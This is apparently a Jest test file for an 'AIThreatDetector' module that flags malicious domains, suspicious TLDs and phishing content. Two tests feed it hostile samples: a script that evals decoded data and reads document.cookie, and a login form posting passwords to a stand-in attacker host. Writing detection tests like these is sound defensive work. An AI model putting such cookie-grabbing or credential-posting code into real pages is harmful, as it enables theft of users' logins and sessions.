const AIThreatDetector = require('../ai-threat-detector.js');

describe('AIThreatDetector', () => {
  let detector;

  beforeEach(() => {
    detector = new AIThreatDetector();
  });

  test('blocks known malicious domains', async () => {
    const result = await detector.analyzeWebsite('http://malware-test.com/dangerous');
    expect(result.blocked).toBe(true);
    expect(result.threats.length).toBeGreaterThan(0);
  });

  test('does not block trusted domains', async () => {
    const result = await detector.analyzeWebsite('https://github.com');
    expect(result.blocked).toBe(false);
  });

  test('reports a protection status', () => {
    const status = detector.getProtectionStatus();
    expect(status).toHaveProperty('level');
  });

  test('flags suspicious TLDs as threats (advisory, not blocking)', async () => {
    const result = await detector.analyzeWebsite('http://free-money.tk/claim');
    expect(result.threats.some(t => t.type === 'SUSPICIOUS_TLD')).toBe(true);
    // A lone suspicious-TLD signal stays below the block threshold — too
    // many legitimate sites use these TLDs
    expect(result.blocked).toBe(false);
  });

  test('escalates protection level on multiple high-severity threats', async () => {
    // Content-based + domain threats should push the level up
    const bad = await detector.analyzeWebsite(
      'http://malware-test.com/dangerous',
      '<script>eval(atob("malicious"));document.cookie</script>',
      ['http://evil.example/x.js']
    );
    expect(['MEDIUM', 'HIGH', 'MAXIMUM']).toContain(bad.protectionLevel);
    const safe = await detector.analyzeWebsite('https://github.com');
    expect(safe.protectionLevel).toBe('LOW');
  });

  test('wildcard domain patterns match subdomains', async () => {
    const result = await detector.analyzeWebsite('http://sub.malware-test.com/');
    expect(result.threats.length).toBeGreaterThan(0);
  });

  test('clean page on safe domain produces zero threats', async () => {
    const result = await detector.analyzeWebsite('https://example.com', '<html><body>hi</body></html>', []);
    expect(result.blocked).toBe(false);
    expect(result.threats.length).toBe(0);
    expect(result.protectionLevel).toBe('LOW');
  });

  test('phishing content is detected', async () => {
    const result = await detector.analyzeWebsite(
      'http://secure-verify-example.cf/login',
      '<form action="http://evil.example/steal"><input type="password"></form>'
    );
    expect(result.threats.length).toBeGreaterThan(0);
  });
});
